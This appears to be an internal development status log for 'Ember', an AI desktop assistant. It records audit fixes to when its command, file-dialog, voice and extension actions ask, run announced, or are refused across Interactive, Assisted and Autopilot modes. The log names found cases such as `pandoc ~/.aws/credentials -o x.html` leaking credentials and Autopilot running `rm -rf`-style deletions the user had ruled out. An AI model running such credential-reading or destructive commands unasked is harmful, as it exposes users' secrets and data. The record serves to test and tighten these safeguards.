(the command window's tab reads “done” while the status says the run is incomplete, for an end that was only cut: to
verify at 269c399); the `stopped()` audit path in flow.ts doesn't carry `outputCut`; the lane's y-4 list (CI's distros
have script(1), so pipes mode and the markerless sweep run only in wsl-launcher-shells.test.ts, whose runner-as-nobody
half needs root; the at-exit gate tolerates two lost tails in three; whether real wsl.exe ends a run when only the
outer shell dies); and that `$PPID` has no classifier row, since the sweep closes it.

**CI fixes since round ten.** At af2ec94 every job passed. The one voice test that failed at 13292a3 (“hears a bare
answer said once one of Ember's questions is asked, without the name”: “Allow it.” never heard as an answer in four
renditions) had no established cause in round ten's entry; it was measured with 200 saved renditions on af2ec94 and
1550bdf and both backends: 149 of 200 (WebAssembly) and 148 of 200 (C API) are written as “allow” by the recogniser,
identically on both trees and per rendition, and every miss is other words in the window (“Lollet”, “Lalet”, “Low it”)
that the engine rightly doesn't take, so the test failed by chance (about 0.4 % of runs for that phrase, about 1 % for
the whole test), and 9a98a19 makes it check each rendition against what the recogniser wrote in the window, failing at
the first rendition when the engine drops “Allow it” (mutation-checked), with the next test's same shape fixed in
r11-voice (c7dcc46). The Windows job at 13292a3 passed with the Ask box open over Notepad (ea4bc03, then 13292a3), so
the fix to the Windows Ask box holds for plain one-line and multi-line text boxes; fields with their own text
providers (Chromium, WPF, Word) are still unchecked. The macOS release test that failed at 13292a3 is fixed by
4d3d21f. The vault leak found on RHEL 8 (the real-window canary, round nine's “What CI found”) was closed at e2cbbf0,
and a typed vault fill on a Chromium page under the borrowed keyboard has no real-window leak test yet. The pushed
head is 0575461 (269c399 and APPROVALS.md), whose CI passed. Nothing of round eleven is pushed yet, so no CI result
exists for the round's tree (r9/r11merge).

**The merge** (a worktree of its own, r9/r11merge from 0575461, which holds APPROVALS.md; lanes merged in the order
r11integ 49458a0, r11safe bff594d, r11cmd b61b68f, r11ui e7bc38f, each checked with the gate before the next; 98
commits since 269c399 at 9aa951b and 101 at 26f8d5f, 4 of them merges, every one with a signature header and the
session's trailer and none with a co-author line, counted on the tree). The conflicts: none in r11integ's and r11safe's; one hunk of CLAUDE.md in
r11cmd's (the lane's “Never” bullet on commands against r11safe's on Ember's own files), each bullet taken from the
lane that changed it; and 12 files in r11ui's, each written from both sides, among them one text for each of the two
cards, true of r11cmd's code (the Autopilot card of r11ui's, withheld output and all; the Assisted card of r11ui's
with r11cmd's promise that a cleared secrets command's output is kept from the model folded in, 226 words),
`FEATURE_CONSENT_VERSION` with one bump each (assisted 3, autopilot 3, which the repair below took to 4, commands 2, autonomy 5), and flow.ts, where
r11cmd's `LIKE_REFUSED_AUTOPILOT` and r11ui's `rootFactOnly` are both kept. Only the merge broke two tests, fixed
inside e7bc38f (the Assisted card's pin and word limit, and §2.5b's wording), and 492f99a undid a loosening the
merge's own policy proof showed: of the 402 steps r11safe's intended file explained, 24 were an ordinary Continue on a
web page titled “Save As”, a question the owner's table doesn't have, so a page's or a page's own dialog is ignored
for the question about a file dialog Ember can't read (the other 378 are native windows and file choosers with no
dialog facts, which stay). A test added at the merge pins that a withheld secret's output stays withheld when the run
was also cut short or lost its end. Review x (b7f91c5; integ-x-1 P1, -x-2 to -x-4 P2, -x-5 to -x-8 P3), repaired in
seven commits, each fix's new tests seen failing first: integ-x-1 (80ead22: over SSH the remote's sent-back rules were
never read against the user's words, so `./cleanup.sh` with “don't delete anything” ran in Autopilot; they are now
read as findings, under every kind their id may be filed under, and refused in Autopilot as `ruled-out` or as like a
refused command; Assisted never checks it); integ-x-2 (e2f1866: Autopilot's card, Home and the notes now name a distro
Podman uses and “Project work” as places every command still asks, autopilot 3 to 4, and the question whether they
should is below); integ-x-3 (b83ee30: Enter, a key or typing in a one-line field whose text is a web address, or names
a folder called “ember”, no longer asks every time and is refused in Autopilot; the folder name counts only under a
data parent, Ember's file names everywhere); integ-x-4 (a1a7ca3: a no is held against an extension's changing tool
only while the task that heard it runs); integ-x-5 (075eeb5: 492f99a's page exemption needs a browser, so an Electron
app's own Save As it can't read whole asks again); integ-x-6, -x-8 (6c0477c, 9aa951b: comment and notes); integ-x-7
(the Assisted card's limit; left). Review y (9aa951b; the ids repeat round ten's merge review's, which had integ-y-1
to -y-3 of its own) found, as written when this was recorded: integ-y-1 (P1: over SSH, Autopilot still runs a deletion
the user's words hold back by naming its object, “run the cleanup script, leave src alone” with gate 2 sending back
`in-script:posix.rm` “Deletes /srv/app/src and everything in it.”: success, asked 0, announced 1, two starts, where
the same words on this computer with `rm -rf src` are refused; 80ead22 builds the remote's findings with no objects,
so only a bare kind's no (“don't delete anything”, “don't push”, “keep it local”) is read; the fix is to count any
hold-back or named negation as ruling out where the objects are unknown, or have gate 2 send each finding's class and
objects, both sides' schemas); integ-y-2 (P1: a1a7ca3 reopens integrations-c11-1 where it mattered, since after a no
every asker tells the worker to finish, the task ends, and the hold ends with it, while extension tools belong only to
the conductor, which acts next: in Autopilot a GitHub extension's push or create-PR runs after a no to `git push`'s
card; the lane's test pinned a refusal until the conversation ended and the merge rewrote it to assert the opposite at
extensions-runtime.test.ts:1202; `taskLive`'s `?? false` also treats “no agent or TaskManager” as not running, the
opposite of the service's own “a check that can't tell counts as running”; the fix is to revert a1a7ca3 or carry a
task's no on until the user next speaks, never to turn it into a question); integ-y-3 (P3: README.md and CLAUDE.md
still say Autopilot asks only where the user or the organisation set it, which e2f1866's card, Home and the notes no
longer say); integ-y-4 (P3: the merge's notes justified the 378 new questions in native file dialogs by “the table
allows to ask”, which APPROVALS.md doesn't say; CLAUDE.md's “Never” bullet on Ember's own files supports them, and the
question is below).

**The second review's repair** (three commits after 9aa951b, each fix's new tests seen failing first). integ-y-1
(769ad4b): where a remote finding's objects are unknown, which is always so since gate 2 sends rule ids with no
objects, words that keep a named thing (“leave src alone”, “keep main”, “src is off limits”, “as it is”) or say no to
acting on one (“don't touch main”, “never restart nginx”) rule it out too (`keepsNamed` in flow.ts), so Autopilot
refuses it as `ruled-out` and nothing more runs; outside Autopilot the card asks as before, so nothing new asks. Words
with neither never count (a plain request, “once CI is green”, “tell me when it's done”, “keep going until it passes”,
“leave it alone”, “keep me posted”, “no need to ask”). The review's probe (“run the cleanup script, leave src alone”,
`in-script:posix.rm`) and a push row (“run the release script, don't touch main”) failed before and are refused now.
integ-y-2 (6c17699): a task's no against an extension's changing tool stands while the task runs and, once it is over,
until the user's next own request to the conductor (`userAsked()`, which main calls through the host's new
`onOwnRequest` as a request of the user's is queued for the conductor; never a suggestion pressed or words heard over
Ember's own voice; a conductor turn and the task's end don't count, and a request while the task still runs doesn't end
its no); a check that throws, or none, counts as running (main's `taskLive` now falls back to running, `?? true`);
still a refusal in Autopilot and a question elsewhere, and the model's line now says the user hasn't asked for anything
new since. integ-y-3 (26f8d5f): README.md's Autopilot paragraph and CLAUDE.md's Autopilot bullet name a distro Podman
uses and Project work, CLAUDE.md saying the owner hasn't ruled on them, pinned by a new test in asking-words.test.ts.
integ-y-4: no change, since no code comment or rule justifies the unreadable native file dialog's question by the
table (policy.ts cites CLAUDE.md's “Never” bullet; only the merge's notes had said “the table”); the owner's question,
(d) below, and a real Windows and macOS Save before release stay open. Gate at 26f8d5f: lint and typecheck clean; `npm
test` 539 files passed and 2 skipped, 18,111 tests passed (18,106 and 5 new), 20 skipped, 0 failed; the build; the
kill-switch deadline 2 of 2; the policy proof as at 9aa951b (pass, 287,678 steps, 0 weaker, 254 stronger, 430
allowed, failClosed 0 of 0, flags lost 0, 24 hard checks); the commands comparison in the default mode only (corpus
299,341, 154 more from the new tests): against 4d64d3a 4,178 looser (4,150 allowed), 28 failures all recorded and
none new, 0 weaker asks, 0 unproven, 60,182 stricter; against main 0 looser, 0 failures, 0 weaker, 0 unproven, 46,736
stricter; exit 1 on the plausibility guard alone (44.9 %, 43.3 % and 49.3 %). The harness drives neither the SSH
sent-back path nor the extensions gate, so integ-y-1 and -y-2 show in the unit tests only. Not run at 26f8d5f: the
renderer journeys, smoke, the other modes of the commands comparison, the desktop suites, the eval, voice, the
footprint budget, remote.yml, Windows and macOS. Left from it: gate 2 sending each finding's class and objects (both
sides' zod schemas) would make integ-x-1's and -y-1's reading exact instead of wide.

**Harnesses and gate, with the head each was measured on.** At 9aa951b: lint and typecheck clean; `npm test` 539 files
passed and 2 skipped, 18,106 tests passed, 20 skipped, 0 failed (a first run found sshwsl-contract's version pin,
fixed into e2f1866); the build; the kill-switch deadline 2 of 2; the fifteen renderer journeys with every switch, 247
passed; smoke 3 ok; at b7f91c5 the seventeen el8 desktop files, 86 passed and 1 skipped (on this machine's python3.12
and at-spi 2.52, not EL8's), `npm run test:sidecar` 151 (python3, not 3.6) and the launcher's pack dry run (six
files); at e7bc38f the voice suite, WebAssembly 43 passed and 1 skipped, the C API 44. The policy proof against main
(01493d0) with round nine's intended file and r11safe's: pass, 287,678 steps, 0 weaker, 254 stronger, 430 allowed (52
and 378), failClosed 0 of 0, flags lost 0, 24 hard checks, the same at e7bc38f and 9aa951b, and 278 stronger and 454
allowed at bff594d before 492f99a; against the safety lane's own tip it shows 120 weaker steps, every one Firefox's
“titles: Save As (page)”, which is 492f99a's intended exemption, kept for browsers by 075eeb5. The commands
comparison, over a corpus of 299,187 cases (the harness's plausibility guard and code unchanged; the departure is
recorded in a new known file beside the others, `known-looser-owner-2026-11-14.json`, outside the repository, which
allows exactly `unknown.*` asks becoming announcements in every mode and, in Autopilot, every ask becoming an
announcement except the organisation's and the user's switch): against 4d64d3a 4,178 looser (4,150 allowed), 28
failures all recorded in that file and none new, 0 weaker asks, 0 unproven, 60,089 stricter; against main (01493d0) 0
looser, 0 failures, 0 weaker, 0 unproven, 46,643 stricter, so nothing is looser than main in Interactive beyond what
the rule says; in Interactive and in Assisted with no match, 512 looser on purpose and 0 outside the mode's limits; in
Assisted with a match 53,291 looser on purpose and 5,885 outside the harness's limits; in Autopilot 194,512 looser on
purpose, 14,315 tighter (the refusals) and 31,834 outside the limits. Both outside-limit counts are the owner's
decision and nothing else: the 500 samples of each are all a secret or a command that outlives Stop, every one
announced, none an organisation's or a user's-switch ask, against limits that are the old text of §2. Every run exits
1 on the plausibility guard alone (44.9 % and 43.4 % of what 4d64d3a ran, 49.3 % of main's on the flow probe), as
before, since the rule turns about 24,000 silent runs at 4d64d3a into announcements and the guard doesn't count those
as runs. The harness can't drive the SSH sent-back path, so integ-x-1 shows in the unit tests only. Not run here: the
eval (no gedit for its apps), the footprint budget, remote.yml's SSH and WSL suites (no sshd, no WSL), Windows and
macOS (real file dialogs and their trees, UIA and AX), `ssh-macos`, a real keyring, platform-python 3.6, the whole
voice integration suite (only voice.test.ts, at e7bc38f), a real microphone and speakers, and a screen reader.

**Consent and departures.** `CONSENT_VERSION` went from 10 to 11 (first run's “Before Ember starts” says what asks, in
every mode, and that a command Ember doesn't know runs and is announced; its `CONSENT_CHANGES` line says the same),
and `FEATURE_CONSENT_VERSION` moved commands 1 to 2, autonomy 3 to 5, assisted 2 to 3 and autopilot 2 to 4: each is
new text agreed again once, and for returning users from 0.1.0 only what 0.1.0 had (the commands card, Interactive) is
said to be asked again. Recorded because they change what a rule says: the closed default is withdrawn and an unknown
program, verb or option runs announced in every mode (§2 “Commands”); Autopilot asks for commands only at the
organisation's and the user's own switch, and refuses what the user ruled out or like it (§2 “Approvals”); Assisted's
check may clear secrets and what outlives Stop; the daily question is text in Home only; and an extension's changing
tool asks, or in Autopilot is refused, after a no, until the user's next own request once the task that heard it is
over (6c17699; docs/DEVELOPING.md's extensions section says the scope, which §2's “Connectors” row and CLAUDE.md's
“After a deny” don't yet name).

**Settled by the integrator, for the owner to overrule** (continuing the tenth round's list). (30) **The daily
question's rule, built as recommended** ((15) above): text in Home's conversation only, never spoken, never in the
bubble or a corner card, and only while Home is open; it asks only about a name the user called their own person or
project by an everyday relation (“my colleague Priya”, “our Atlas project”), never a doctor, therapist, lawyer,
counsellor or sponsor. For: no list names every clinic or medicine. Against: it asks less often and never about a name
only mentioned; a name memory already holds facts on is still never asked. (31) **A command like a refused one is
refused in Autopilot**, a program Ember doesn't know after a no to code it couldn't read included, since it may be the
refused one done another way (`LIKE_REFUSED_AUTOPILOT`, r11cmd's departure 3); Interactive and Assisted ask. (32) **A
write or deletion of what Ember can't name, and a terminal's remote-control verb Ember doesn't know, are refused in
Autopilot**, and `ember …` asks in Interactive (`unclear.ember-program`: Ember's own program); see the questions. (33)
**After any no, an extension's changing tool asks in Interactive and Assisted and is refused in Autopilot**, while
the task that heard the no runs and, once it is over, until the user's next own request to the conductor, and for the
rest of the conductor's turn when no task put the question (a1a7ca3, widened by 6c17699 after the second review found
the task's end too short, integ-y-2; above). A request in a voice Ember couldn't check (`voiceUnchecked`) counts as
the user's own here; see Left. (34) **A step in a native file dialog Ember can't read whole asks in Interactive and
is refused in Autopilot**, with the exceptions r11safe built (a page's own “Save As”, an Electron app's excepted), on
CLAUDE.md's “Never” bullet on Ember's own files; see the questions. (35) **An utterance made only of answer words is
held, never taken as a yes**: the unlisted yeses are the owner's to accept or not.

**Questions for the owner** (docs/APPROVALS.md: a stricter row is the owner's, and nothing more is built on any of
these until they answer; each is built as it stands, stricter than the table). (a) **Code Ember can't read, in
Interactive.** `unclear.*`: inline code in a language it doesn't parse, a script the task has just written, a program
fed from a pipe or a variable it can't see. Now: it asks in Interactive, goes to Assisted's check and runs in
Autopilot (APPROVALS.md's “one point the owner has not yet ruled on”). For asking: it may be any dangerous thing and
nobody has read it. Against: “only dangerous commands”, and `python3 a.py` of a script the task just wrote is ordinary
work, so a script a task writes asks before it runs. (b) **Root in Assisted.** Where Ember itself runs as root, every
command asks in Assisted without the check (`notReviewable` for the root capability), and Home's note and the commands
card say so; by the table a command as root is a dangerous class, which the check lets go when the request was about
it. For: as root every command is a system-wide change, and the copy says what the code does. Against: the table,
Autopilot runs them, and a person who runs Ember as root and chose Assisted is asked for every `ls`. (c) **A distro
Podman uses and Project work ask every command in Autopilot.** `autopilotAsks` reads the distro's rule as the user's
own switch (shown locked in Home) and a project's chosen command folder the same; Autopilot's card (autopilot 4) names
both. For: Podman's machine is a tool's, and Project work's card is how a typed command is reviewed. Against: the
table has Autopilot ask only the person's and the organisation's own settings. (d) **Unreadable native file dialogs.**
A Save, Open or Enter in a native file dialog whose name and folder Ember can't read whole (text cut at 200
characters, a path bar that doesn't show the folder, an unnamed field, an Electron app's own Save As) asks every time
in Interactive and is refused in Autopilot; 378 steps of the policy proof's corpus are new questions of this kind, and
a real GTK Save read whole stays announced. For: where Ember can't tell that a file isn't its own settings, audit log
or policy, CLAUDE.md's “Never” bullet says each step asks and Autopilot refuses. Against: APPROVALS.md has no such row
and says not to trade a question for safety, and if Windows' or macOS's real dialogs read as unreadable every Save in
Notepad or TextEdit asks (not yet seen on a real dialog). (e) **Autopilot refusing what it can't name.** A write or
deletion of a target Ember can't name (`$X`, `$(…)`, `~bob/x`) and a terminal remote-control verb Ember doesn't know
are refused in Autopilot, and the model can name the place plainly and send it again; the table has Autopilot run what
it can't read. For: either may be Ember's own records or the user's own terminals, which are never. Against: Autopilot
“asks nothing” and here it stops, and `sed "$F"` used only to read is refused too. Beyond these, the owner's still:
(30)'s rule for the daily question, whether the unlisted yeses (“Of course”, “Absolutely”) should count as a yes, and,
from before, whether Windows needs the rule that takes the foreground back after the Ask box's handover, now that the
plain text boxes are fixed (ea4bc03, 13292a3).

**Left.** Open for round twelve: CI on r9/r11merge (nothing of round eleven is pushed, so none has run); a point
to review from integ-y-2's repair, that a request in a voice Ember couldn't check (`voiceUnchecked`: every spoken
request on Windows and macOS, and every Listen once) counts as the user's own next request and so clears an ended
task's no against an extension's changing tool, though such a request is never the user's own words for commands;
gate 2 sending each finding's class and objects (above); the fields with their own text providers that may still hand
their app the foreground (Chromium, WPF, Word), and what only CI's WSL jobs can show. By package, the lists above. The
re-rate's P3s that no package took up (those not named as fixed above): companion-r11-2 (P3: an unsent draft in the
Ask box survives Forget everything, sign-out and an account change), companion-c11-2 (P3: the extensions gate's
announcement reports “said” while it is held back); first-run-r11-1 (P3: under the organisation's lockdown or with
`features.voice: false` the try step tells a new user to turn on “Hey Ember” in a switch that is locked off),
first-run-c11-1 (P3: the “about you” step offers “Ember, get to know me” by voice when Ember can't hear); home-r11-1
to -r11-4, home-c11-1, home-c11-2; install-docs-r11-3 (P3: Better recall's real-model test never runs in CI and its
folder switch isn't documented), -r11-4 (this record's STATUS.md), -c11-1 (P3: README's removal steps never say to
delete the macOS Keychain item “Ember Safe Storage” or the Linux keyring entry that also unlocks vault.json);
memory-r11-3 (P3: common ways of changing your name still don't replace the profile's), memory-c11-2 (P3: Better recall's download can't be cancelled), and r10-4 to r10-6
and c10-3; reliability-r11-2 (P3: starting Ember again while it is still quitting is lost), -r11-3 (P3: the setup
check has no keyring row, though five things depend on it); safety-privacy-r11-4 (P3: a hand edit that empties the
never-look list goes through silently), -c11-1 (P3: a menu item or row whose name carries Ember's path is announced);
tasks-approvals-r11-2 (P3: natural typed stops still go to the model while a task is at work); voice-listening-r11-3;
commands-remote-r11-6 to -r11-8 and c11-5 (P3: Interactive's carried-text announcement is headed “as you asked” over
its own “without asking as you let me”; `kubectl set env --list` and `gcloud run services describe` are described as
changes; a fetch that was asked and allowed doesn't mark its file as a download; `loginctl enable-linger` is described
as shutting down); and round ten's lists wherever this entry doesn't name them fixed. integrations-r11-2 (P3: without a keyring the
provider's card asks again at each start with no line saying why) is answered by reliability-r11-1's fix (5ad3260:
under Model provider, after the yes, that it lasts until Ember closes for want of a keyring, and at a start that
withdrew it, why and how to have it again). The model-facing run_command
rule (worker-persona.ts, worker.ts) still says dangerous commands “stop and ask the user”, true in Interactive and not
in Autopilot (model-facing, not user copy).

### Product audit fixes, twelfth round (2026-11-14)

Each area was rated again at 8015720 (round eleven's pushed head, CI green on all 18 jobs), by a re-rater and a
challenger, under docs/APPROVALS.md's rule (for commands, a P1 is a dangerous command that runs unasked in Interactive
or a broken refusal or "never"; an ordinary or unknown command that asks, or a question in Autopilot beyond the
person's and the organisation's own settings, is friction, a P2). Scores (re-rater / challenger): Home 9.2 / 9.1; first
run and setup 9.1 / 8.7; reliability and platform 9.1 / 8.6; speaking 8.8 / 8.7; install, docs and developer
experience 8.7 / 8.7; tasks and approvals 8.7 / 8.7; accessibility and copy 8.7 / 8.6; memory 8.7 / 8.3; models,
providers, extensions and projects 8.6 / 8.5; companion and Ask 8.5 / 7.5; listening 7.9 / 7.4; commands, WSL and SSH
7.5 / 7.0; safety and privacy 7.6 / 7.4. Home stayed at 9 from both; first run fell to 8.7 from the challenger. The
P1s: commands-remote-r12-1 (passwords in common config files neither secret paths nor hidden) and -r12-2 (the user's no
in ordinary words not read, so Autopilot ran what they ruled out), both raters; safety-privacy-r12-1 and -c12-1 (any
app's list of files could delete, move or rename the folder that holds Ember's data, announced) and -r12-2 (Ember's
extensions and logs folders not recognised, and a planted extensions.json still started); voice-listening-r12-1 (a
spoken switch to a mode that asks less taken on words Ember can't tell from other sound) and -r12-2 (raised by the
challenger: a follow-up's nameless words over other sound counted as the user's own for commands); companion-c12-1 (a
background task's countdown and Stop left on the bubble after its command started). Four lanes, each from 8015720, each
package fixed, reviewed twice (x, then y) and repaired after each review.

**r12-safety** (lane r12safe; fix 343d27c to a5d321c, repair d0b0a45 to 906e26c, resolve cd45e77, 453950c, 261757d).
safety-privacy-r12-1 and -c12-1 (P1, 343d27c, narrowed by 9b41eb3 and cd45e77): in any app's list of files (an Open or
Save dialog, a file manager Ember has no row for), a step that removes, moves or renames the folder that holds Ember's
data (`listReachesEmberData`: a removing key, F6 and F8, Windows' Ctrl+D, a menu item or button that moves, a dialog's
yes to one it names) asks every time and Autopilot refuses it, judged by what the step does, never by the app, and only
where the view lists files (`filesInView`: a chooser, a window titled with a folder, or rows only a list of files shows;
a spreadsheet's "Local" or a music app's "Library" goes as before: review x12-2). safety-privacy-r12-2 (P1): Ember's
extensions, logs and run folders are told by what they show (343d27c), and extensions.json is sealed with the keyring
(a137bea, `ExtensionSeal`, extensions-seal.bin): an item the seal doesn't hold is withdrawn, never probed or offered,
and says so in Home until the user agrees again; existing installs are asked once (fail closed, said in CHANGELOG).
A seal of each plugin's own copied folder (7c021ef, for review x12-4) was reverted (453950c) on review y12-2 and y12-3:
a plugin's own runtime writes beside itself, and sealing that made every Python plugin need agreeing again.
reliability-c12-1 (P2, df8c5f9 with 9a7bb4b, repaired d0b0a45): a vault file Ember can't parse is kept aside
(vault.json.bad-<ms>) and never written over; one that only failed to read is retried once and then left where it is
(x12-1: a passing EMFILE had moved a healthy vault aside), and Home says which (x12-6); Forget all removes the kept
copies. memory-r12-1, -c12-1, -c12-2 (P2, f75d710, narrowed 906e26c and 261757d): a password said in a sign-in's own
form, a user and value with only a space, and a wallet's seed words after the wallet is named are refused (y12-4 took
back "My Netflix is sunshine" and unnamed seed words, kept as on 8015720). P3s: kdesu, lxqt-sudo, gksu and their kin
are password prompts (dfcd2d2, safety-privacy-r10-2); new never-look defaults, GNOME Secrets on Linux and Proton Pass,
NordPass and RoboForm on a Mac (daf8f63, r10-5). Left: r12-safety-x12-4 (P2: a plugin's own copy under
extensions/plugins/<id>/ is not sealed; a file pasted there runs at the next launch); y12-4's remainder (owner, below);
y12-5 (P3: a partly unreadable vault is copied aside at each start and Home's warning clears only with Forget all);
Enter in GTK's rename popover is announced; other languages' button labels in a chooser; safety-privacy-c12-2, r11-4,
c11-1, r10-4, r9-6; memory-r12-2, -r12-3, -c12-3, -c12-4; reliability-r12-1, r11-2, r11-3.

**r12-commands** (lane r12cmd; fix 2a2becf to abf7432, repair 71222a0 to 4fab622, resolve eb7af5f to 0ea8e96).
commands-remote-r12-1 (P1, 2a2becf, 064d499, 7f54ef3, 34e754d): mail, WordPress and PHP, XML, Redis, LDAP, Wi-Fi and
NetworkManager, Subversion, SMB, sbt, Ivy, getmail and neomutt settings are secret paths, and the redactor hides their
passwords (1 MiB of each new pattern's worst start: 139 to 216 ms for the whole redactor, on the output path through
`redactSecretsYielding`, which gives Stop its turn). commands-remote-r12-2 (P1, e3d0430, 7fb07d4, eb7af5f): the user's
no is read as people say it (`saysNoTo`: don't, never, without, the modal no "mustn't", "can't", "not allowed", the
passive "pushing is not allowed", "leave the remote alone", a no split from its verb by commas), only where it governs
the step ("no problem, just push it", "No, push it to main" stay requests). y11-8 (P1, 3c9c235, e2d98f6, f0b51f2,
0ea8e96): a download or a conversion over an existing file, or over its own input, asks; f0b51f2 also found and fixed
that 3c9c235's converter row never read its arguments (`pandoc ~/.aws/credentials -o x.html` ran unasked). y10-4 (P1,
f2fa6d9, 31a08a0, b01f641): a file's contents sent inside an image, registry or package name, or an option's address,
ask, also through a variable. commands-remote-c12-2 (P2, 6586eec, eb27e34, 14a6e40, c7eb3e1): opening files or the home
folder to other accounts asks. tasks-approvals-r12-1 (P2, ba275f1, 71222a0, 69b6afb): in Assisted the check may clear a
command as root the request was about, on this computer and over SSH (gate 2), as the table says (owner question (b)
of round eleven, built to the table); the commands card says so (`FEATURE_CONSENT_VERSION.commands` 3). commands-remote-
r12-4 and -c12-1 (P2, 39a1201, abf7432, ef122c1, 4fab622): Cloud Run reads, Kubernetes and Helm dry runs, `kubectl set
env --list`, a bare `mount` listing, `swapon --show` and `losetup -a` run, and docker add-ons and kubectl plug-ins run
announced by name with their words judged (dangerous words ask, and keep cloud.change). accessibility-r12-1 (21e2497):
a countdown for a command the user didn't ask for is headed "About to run this". commands-remote-r12-3 (f29a400):
Autopilot's lines say what it did. The model-facing run_command rule names no mode (7e9915d). Review y12-8 (P1, before
this package, 91827ce): `oc whoami -t` is a secret. Left: intent.ts `affirmed()` reads a no to the end of its part (P2,
as on main); npx and npm exec of an installed tool ask (P2); gh's, npm's and other cloud CLIs' unknown verbs and a docker
group's unknown sub-verb ask (P2/P3); pdftoppm, pdftocairo, gs, sox and inkscape outputs are not converter outputs
(P3); a variable filled by `read` or copied from another isn't followed (P3); c11-5, `journalctl --vacuum-*`,
tasks-approvals-r12-2 and -c12-1 (P3); and the owner questions below.

**r12-voice** (lane r12voice; fix 350a482 to ec04f1d, repair 7bf8478 to 34b9842; review y found three P3s, left).
voice-listening-r12-1 (P1, 350a482): a spoken switch to a mode that asks less is refused on words Ember can't count as
the user's own (`ModeIntentHeard.unchecked`, from `voiceUnchecked`) unless Voice Match verified them, and Home opens at
the mode's row; one that asks more stays anyone's. voice-listening-r12-2 (P1, a8e8d5f, 7bf8478): a follow-up's nameless
words over other sound or where nothing can tell, a conversation's where nothing can tell (x12-4), and what follows the
user's "Hey Ember" and a pause while other sound plays are marked `heardOverSound`: heard, never the user's own words
for commands, also when they trail off and are held (x12-1); Assisted's check still reads them (x12-2, CLAUDE.md).
companion-c12-1 (P1, 732d29b): a background task's countdown and Stop leave the bubble once its command starts.
companion-r11-1 and -c11-1 (P2, 6c7ed29, 58820f8): a background task's announcements and its waiting line reach the
bubble and screen readers through a claim of their own ("aside") that never holds a foreground line or question back;
an announcement that couldn't show within 2 minutes is dropped. voice-speaking-r12-1 and -r12-2 (edd10fe, ec04f1d,
792ddb2, 34b9842): everyday Italian emails that open with a greeting are read in the Italian voice, a passage's own
one-word label is said in its voice, and an English label or an English email that only opens with an Italian
greeting stays Kitten's. Left: r12-voice-y12-1 (P3: after "Hey Ember" and a pause where nothing can tell whether sound
plays, the request is unmarked, unlike the follow-up and conversation windows), -y12-2 (P3: ENGLISH_LABELS is an
allow-list, "Heads-up:" misses it), -y12-3 (P3); voice-listening-r12-3, r11-3, c11-1; voice-speaking-c12-1, -c12-2;
a German one-sentence notice after a lead-in; companion r11-2, c11-2, r10-*.

**r12-ui** (lane r12ui; fix f54b1d8 to 7f5b873, repair a282e8d to 18ce80b, resolve 2e1db15).
integrations-r12-1 and -c12-1 (P2, 9124f0b, a282e8d, 2e1db15): in Assisted an extension's call that would ask because
its tool changes things or its server is on the internet goes to the check against the turn's own words (never while a
no stands, x12-1; never for Ember's data, a tainted conversation or a changed list; asks unchecked when the quoted call
would be cut or is over `STEP_CHECK_MAX`, y12-1), announced on a match and audited `mode: "assisted"`; the extensions
card (5) and Assisted's card (4) say so; the conversation's bubble says "Checking this step against what you asked…"
(x12-7). integrations-r12-2 (P2, f54b1d8, 60e4d34): a failed call taints only as a result would; its text reaches the
model only in Ember's `<extension_failure untrusted>` tag, and hidden characters or markup like Ember's own taint
(x12-2). integrations-r10-4 (9640075, d69cf16 with de92929): a question nobody answered is not a no, and Stop is told as
itself (x12-3). first-run-c12-1 (P2, 6e6b7fc, 6fa2f5c): a returning Assisted or Autopilot user keeps their mode through
first run's agreement. install-docs-r12-1 (P2, b0712cd) and the Home P3s (8ff075d with 3b33b08, 27284a6): README, the
commands guide and Home say what each mode does with commands. accessibility-r12-2 (8f3337e): long paths wrap at 420
px. install-docs-c12-1 to -c12-3 (a2254be, a4d3a90): the doctor's Speech row, README, the remote's environment
switches. Left: COMMANDS_CARD_ASKS (P3, a commands-card text change: not batched into this round's commands 3, whose
text is the commands lane's); first-run-r12-1 to -r12-3 and -c12-2's offer once the policy is fixed; home-r12-2's
privacy-list line; accessibility-r12-3 in part; the two prose failure texts that don't taint (as a result with that
text); app steps' `stepCheckPrompt` still slices at 4,000 characters (a refusal there is a policy change). Process: three
lane commits fail on their own and are fixed by the next (df8c5f9 by 9a7bb4b, 8ff075d by 3b33b08, d69cf16 by
de92929): lane commits are not rewritten, and each merge commit passes.

**The merge** (a worktree of its own, r9/r12merge from 8015720; lanes merged by hand in the order safe, commands,
voice, copy, one `--no-ff` merge commit each: 1e4371e, 79bfa1d, c6f77b2, 1ec2f56; lanes/r12merge/NOTES.md). The first
three had no conflict. The fourth conflicted on one line in two files: `FEATURE_CONSENT_VERSION` and its pin in
sshwsl-contract.test.ts, where the commands lane had commands 2 → 3 and the copy lane extensions 4 → 5 and assisted 3 →
4; each card changed in one lane only, so each keeps one text and one bump (commands 3, extensions 5, assisted 4), and
consent.ts's comment says what commands 3 changed. `CONSENT_VERSION` stays 11 (nothing new is read, sent or kept).
Judged together and found right: Assisted's card (4) already says the check may clear a command that changes the
system and never what the user or the organisation set to ask, so it is true of root in Assisted without a second
text; an unsealed extension has no tools, so the Assisted check reaches only sealed ones; `heardOverSound` makes speech
`voiceUnchecked`, which the commands lane's "the user's own words asked for exactly" never counts and Assisted's check
(the extension call's too) still reads; Ember's new files (extensions-seal.bin, vault.json.bad-N) are in policy.ts
`EMBER_FILE`, and commands refuse Ember's data folder as a whole. Nothing only the merge broke. Then one docs commit
brought CHANGELOG 0.1.1, README, docs/COMMANDS-WSL-SSH.md, CLAUDE.md and .claude/rules/agent-and-policy.md to the merged
code (the copy lane's CHANGELOG splice, which its session couldn't write; root in Assisted; a mode by voice on unchecked
words; the extensions seal and the one-time agreement; the safety, commands, memory, voice and companion lines above).

**Harnesses, with the head each was measured on.** Policy proof (`--base trees/main-01493d0 --intended
allow/intended-round9.json --intended lanes/r11safe/intended-r11.json`), at 79bfa1d and at 1ec2f56: PASS, 287,678
steps, regression 0 weaker / 254 stronger, equivalence 0 weaker (430 allowed) / 254 stronger, failClosed 0 / 0, flags
lost 0 gained 0, 24 hard checks (the same 254 as round eleven's head). Commands comparison (corpus 304,576 cases;
baselines 4d64d3a, 848a566 and today's main 01493d0): with round eleven's known file alone, each baseline shows 261 new
looser cases and 3 weaker asks, the commands lane's intended set. They are 28 distinct commands, each checked against
APPROVALS.md's dangers and found none (listings: `mount`, `mount -l`, `mount -t ext4`, `mount | grep sda`, `swapon
--show`, `losetup -a`; reads: four gcloud list/describe forms; dry runs: three kubectl and one helm; `kubectl set env
--list` twice; ten docker add-on and kubectl plug-in forms, run announced by name); every mount that names a device or a
folder, `-a`, `--bind` or remount, and every swapon or losetup that changes something, still asks system.kernel. The 3
